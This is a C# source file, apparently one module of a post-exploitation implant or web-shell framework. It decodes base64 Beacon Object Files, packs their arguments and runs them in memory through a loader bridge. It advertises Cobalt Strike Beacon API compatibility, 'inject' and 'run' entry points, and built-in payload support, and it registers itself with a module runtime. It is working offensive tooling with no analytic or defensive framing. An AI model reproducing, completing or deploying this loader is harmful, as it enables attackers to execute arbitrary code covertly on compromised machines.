using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class BofModule
    {
        private static byte[] ParseCoff(IDictionary<string, object> args)
        {
            string[] keys = new string[] { "coffBase64", "bofBase64", "bofBytes", "bytes", "dataBase64", "moduleBase64", "data", "dllBase64" };
            for (int i = 0; i < keys.Length; i++)
            {
                string s = Util.StrArg(args, new string[] { keys[i] }, "").Trim();
                if (s.Length == 0) continue;
                try
                {
                    byte[] b = Wb64.Decode(s);
                    if (b != null && b.Length > 0) return b;
                }
                catch (Exception) { }
            }
            return null;
        }

        private static byte[] PackedArgs(IDictionary<string, object> args)
        {
            string hex = Util.StrArg(args, new string[] { "argHex", "argsHex" }, "");
            if (hex.Trim().Length > 0)
            {
                string h = hex.Trim();
                byte[] outb = new byte[h.Length / 2];
                for (int i = 0; i < outb.Length; i++) outb[i] = Convert.ToByte(h.Substring(i * 2, 2), 16);
                return outb;
            }
            string b64 = Util.StrArg(args, new string[] { "argBase64", "argsBase64", "argBytes" }, "");
            if (b64.Trim().Length > 0)
            {
                try { return Wb64.Decode(b64.Trim()); } catch (Exception) { }
            }
            string text = Util.StrArg(args, new string[] { "argText", "argsText", "args" }, "");
            if (text.Length > 0)
            {
                byte[] tb = Encoding.UTF8.GetBytes(text);
                byte[] outb = new byte[4 + tb.Length];
                outb[0] = (byte)(tb.Length & 0xff);
                outb[1] = (byte)((tb.Length >> 8) & 0xff);
                outb[2] = (byte)((tb.Length >> 16) & 0xff);
                outb[3] = (byte)((tb.Length >> 24) & 0xff);
                Buffer.BlockCopy(tb, 0, outb, 4, tb.Length);
                return outb;
            }
            return new byte[0];
        }

        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            bool supported = IntPtr.Size == 8;
            o["success"] = true;
            o["module"] = "bof";
            o["typeName"] = "BofModule";
            o["processArch"] = IntPtr.Size == 8 ? "amd64" : "x86";
            o["supports"] = new string[] { "info", "inspect", "run", "execute", "inject", "bof" };
            o["argFormats"] = new string[] { "argHex", "argBase64", "argText" };
            o["supported"] = supported;
            o["supportsLocalPayload"] = true;
            o["supportsBuiltinPayloads"] = true;
            o["beaconApi"] = "BeaconDataParse/Extract/Int/Short/Ptr, BeaconOutput/Printf, BeaconFormat*, BeaconIsAdmin";
            if (!supported) o["reason"] = "C# BOF loader requires 64-bit process";
            return o;
        }

        public object inspect(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                byte[] coff = ParseCoff(args);
                if (coff == null || coff.Length < 20) throw new ArgumentException("coffBase64 is required");
                o["success"] = true;
                o["size"] = (long)coff.Length;
                o["info"] = "machine=0x" + (coff[0] | (coff[1] << 8)).ToString("x") + " sections=" + (coff[2] | (coff[3] << 8)) + " size=" + coff.Length;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = ex.Message;
            }
            return o;
        }

        public object run(IDictionary<string, object> args) { return Execute(args); }
        public object execute(IDictionary<string, object> args) { return Execute(args); }
        public object inject(IDictionary<string, object> args) { return Execute(args); }
        public object bof(IDictionary<string, object> args) { return Execute(args); }

        private static object Execute(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            string fnName = Util.StrArg(args, new string[] { "functionName", "function", "entry" }, "go").Trim();
            if (fnName.Length == 0) fnName = "go";
            try
            {
                byte[] coff = ParseCoff(args);
                if (coff == null || coff.Length == 0) throw new ArgumentException("coffBase64 is required");
                byte[] packed = PackedArgs(args);
                string output = BofBridge.Execute(coff, packed);
                o["success"] = true;
                o["functionName"] = fnName;
                o["coffSize"] = (long)coff.Length;
                o["exitCode"] = 0;
                o["output"] = output ?? "";
                o["outputBase64"] = Convert.ToBase64String(Encoding.UTF8.GetBytes(output ?? ""));
                return o;
            }
            catch (Exception ex)
            {
                Dictionary<string, object> e = new Dictionary<string, object>();
                e["code"] = "BOF_ERROR";
                e["message"] = ex.Message;
                o["success"] = false;
                o["functionName"] = fnName;
                o["exitCode"] = 1;
                o["error"] = e;
                o["message"] = ex.Message;
                return o;
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("bof", new BofModule());
        }
    }
}
